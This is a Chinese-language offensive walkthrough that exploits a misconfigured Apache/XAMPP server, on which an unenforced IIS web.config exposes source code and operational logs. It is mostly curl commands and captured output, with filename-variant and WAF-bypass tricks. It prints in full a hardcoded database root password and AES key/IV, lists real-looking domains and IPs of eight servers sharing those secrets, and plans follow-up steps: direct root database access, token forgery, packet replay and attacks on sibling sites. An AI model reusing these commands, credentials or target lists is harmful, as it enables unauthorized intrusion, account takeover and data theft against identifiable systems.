# 场景
目标 Windows + Apache 2.4.58 (Win64) + PHP/8.2.12（XAMPP，物理路径 C:\xampp\htdocs），站点目录里留着 IIS 时代的 web.config：
  <rule name="con" ...><match url="^con(/.*)?$" /><action type="Rewrite" url="http://localhost:8080/{R:0}" /></rule>
  <requestFiltering><fileExtensions><add fileExtension=".js" allowed="false" /></fileExtensions></requestFiltering>
Apache 不解析 requestFiltering，于是「声明禁止」的 .js 依然 200 明文返回 → 整个应用目录（源码/日志/运维导出）实际匿名可读。

前置：无需任何认证/Cookie/token。证书不受信需 -k；本机有 HTTP 代理必须 --noproxy '*'（否则被代理侧规则污染结论）。

# ------------------------------------------------------------------
# 0) 指纹 + 目录基线
# ------------------------------------------------------------------
curl -k -sS --noproxy '*' -D- -o /dev/null https://TARGET/api/ws/__nope
# 404 + Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
# 同站为 PHP 面（根目录另有 admin/login.php、login.php、phpinfo.php 一类入口）
curl -k -sS --noproxy '*' https://TARGET/api/ws/
# 743B 空壳页，内部 window.location.href='https://localhost' → 目录索引不可用于枚举

# ------------------------------------------------------------------
# 1) 定性：读 web.config（这一步本身就是判据）
# ------------------------------------------------------------------
curl -k -sS --noproxy '*' -D- -o web.config https://TARGET/api/ws/web.config
# 期望：HTTP/1.1 200, Content-Length: 1409, Last-Modified: 2025-05-30
#       body 含 ^con(/.*)?$ 的 rewrite 与 .js allowed=false

# ------------------------------------------------------------------
# 2) 拉全量服务端源码（web.config 说禁止 .js，实际可下 = 过滤器未生效）
# ------------------------------------------------------------------
curl -k -sS --noproxy '*' -o websocket-server.js -w '%{http_code} %{size_download}\n' \
  https://TARGET/api/ws/websocket-server.js
# 期望：200 67258，Content-Type: text/javascript

# 多写法复验（同 200 更稳）
for s in '.js.' '.js%20' '.JS' '.j%73'; do
  curl -k -sS --noproxy '*' -o /dev/null -w "$s -> %{http_code} %{size_download}\n" \
    "https://TARGET/api/ws/websocket-server$s"
done

# ------------------------------------------------------------------
# 3) 源码里挖凭据（明文硬编码）
# ------------------------------------------------------------------
sed -n '40,60p' websocket-server.js
# 实测输出（原文，文件 43-48 行）：
#   host: "127.0.0.1", user: "root", password: "wp?KmU6-r..fuU", database: "clients"
sed -n '635,650p' websocket-server.js
# 实测输出（643-645 行）：AES-256-CBC
#   key = "@zxfNM=q>Drm`6VP)!:u-A~;92E<.?wR"
#   iv  = "G8v!h3*Y.P+pFm/;"
grep -nEi 'password|passwd|secret|createCipher|iv *[:=]|token|appid|listen|3306' websocket-server.js | head -60

# ------------------------------------------------------------------
# 4) 同目录运维导出（设备/账号流水 + 日志，价值高于源码）
# ------------------------------------------------------------------
curl -k -sS --noproxy '*' -o mov_connect.txt -w '%{http_code} %{size_download}\n' \
  https://TARGET/api/ws/mov_connect.txt
wc -l mov_connect.txt
# 期望：200 753217；13202 行，形如
#   134076927588163409---shunli2---2026-10-18 03:23:53.368
#   → 2565 个唯一设备 ID、shunli1..shunli11 共 11 个运营账号

curl -k -sS --noproxy '*' -o mov_change.txt https://TARGET/api/ws/mov_change.txt
# 期望：200 237192；行如
#   设备id:xxx---下发的域名:dsfc8989.name---下发的账号:diaoyutai09---当前登录账号:shunli2
#   → 直接产出同团伙其它站点域名（本例另见 dabao666.name / ylfccc1687.name），可横向扩面

curl -k -sS --noproxy '*' -o error_log.txt -w '%{http_code} %{size_download}\n' \
  https://TARGET/api/ws/error_log.txt
# 期望：200 639783；堆栈含绝对路径 C:\xampp\htdocs\api\ws\websocket-server.js:1253
#   686 组崩溃记录，行号分布 298×1026 / 915×529 / 1294×438 / 984×230 / 873×167 / 1725×125
#   / 972×81 / 1586×35 / 1712×31 / 1253×31 → 等于一张被真实调用的 handler 行号地图，
#   用于校正后续读源码的位置（也说明这些分支正被生产流量走）

curl -k -sS --noproxy '*' -o package.json https://TARGET/api/ws/package.json
# 127B：express ^4.18.2 / mysql2 ^3.22.1 / websocket ^1.0.34 / ws ^8.16.0
curl -k -sS --noproxy '*' -o package-lock.json https://TARGET/api/ws/package-lock.json
# 36.6KB，可锁出精确版本再对已知漏洞

# ------------------------------------------------------------------
# 5) WebSocket 面（备用；面板角色需 DB 内有效 token）
# ------------------------------------------------------------------
# 匿名可 101 建连，但业务角色被拒，回 {"type":"error","message":"cao ni ma"}
# wsprobe.js 要点：
#   const tls=require('tls');
#   const s=tls.connect({host:HOST, port:443, servername:DOMAIN, rejectUnauthorized:false}, ()=>{
#     s.write(`GET ${PATH} HTTP/1.1\r\nHost: ${DOMAIN}\r\nUpgrade: websocket\r\n`+
#             `Connection: Upgrade\r\nSec-WebSocket-Key: ${Buffer.from(crypto.randomBytes(16)).toString('base64')}\r\n`+
#             `Sec-WebSocket-Version: 13\r\n\r\n`);
#   });
#   收到 101 后发送掩码文本帧：{"pid":"testslr1695","itype":"slr_panel","subc":"join","token":"dummy"}
# 帧构造：0x81 | (0x80|len)，掩码 4B，payload 逐字节 XOR
#
# 结论：WS 本身不构成未授权数据面（源码里 tokenExists 是参数化 SQL 校验），
#       拿到 root 口令且 3306 有出口时，优先直连取库；否则 WS 只作指纹/后续伪造报文的跳板。

# ------------------------------------------------------------------
# 6) 同模板横向面（2026-11-03 复验；7 站文件与 shunlipingan 版 md5 完全相同）
# ------------------------------------------------------------------
# 同一套模板批量部署在至少 8 个站点，仅域名/IP 不同，凭据与 AES key/iv 完全通用。
# 改域名重跑【0】→【2】即可判定：同一句 200 / 67258 且 md5 = d4d2bfb8ca33861977e2dc49add583c4
#   dsfc8989.name      47.75.117.207    200/67258  ← 数据量最大的一台
#   dabao666.name      47.57.228.64     200/67258
#   hetianxia.name     47.57.15.223     200/67258
#   dongfangshuye.name 8.212.10.123     200/67258
#   zhangzi888.name    47.57.5.132      200/67258
#   money888.name      47.57.229.65     200/67258
#   ff8861885.name     47.57.247.104    200/67258
#   (首验) shunlipingan.name / 47.57.185.140
#
# dsfc8989 单站规模（说明是活跃控制面，不是历史备份）：
#   mov_connect.txt 200/8676571B → 145148 行、31474 个唯一设备 ID、16 个运营账号
#     （godfather / diaoyutai00,06,07,08,09,111…115,88 / ws120822 / ws120833 / 530 / qq123）
#     最新记录 2026-11-04 01:38（采集时点 2026-11-03 17:41 UTC）
#   mov_change.txt  200/3134732B → 一次性吐出 10 个下发域名及分布，整片集群直接串起来
#   error_log.txt   200/6871322B → C:\xampp\htdocs\api\ws\websocket-server.js:918
#   行格式解析：
awk -F'---' '{print $1}' mcn.txt | sort -u | wc -l   # 唯一设备数
awk -F'---' '{print $2}' mcn.txt | sort -u           # 运营账号列表（撞库/设备接管/钓鱼定向）
# 端口面：80/443 open，21/22/3306/3389/6379/8080/888/8888/8443 全部 filtered（nmap）。

# ------------------------------------------------------------------
# 判据汇总
# ------------------------------------------------------------------
# 命中 = ① web.config 200 且声明 .js allowed=false；② 同目录 .js 及多个变体均 200 明文返回；
#        ③ 源码含明文 DB 口令 / AES key/IV；④ .txt 运维导出可下且行格式符合业务流水。
# 未命中常见原因：
#   - Apache 侧另挂 WAF（SafeLine/ModSecurity）全 403 → 换后缀变体、尾加点、分号路径参数
#   - 目录索引是空壳页且文件名猜错 → 用 error_log/package.json/rewrite 目标反推真实文件名
#   - CDN 只缓存入口 HTML → 加随机 query 或 --resolve 直打源站 IP
# 后续可打：
#   - 3306 有出口 → root 直连 clients 库（口令见源码），改运营账号表/写面板 token 进后台
#   - 有 AES key/iv → 构造面板加密报文，配合 mov_connect 里捡到的真实设备 ID/账号做重放
#   - mov_change 的下发域名 → 同团伙兄弟站点，套同一套 /api/ws/ 路径先打一轮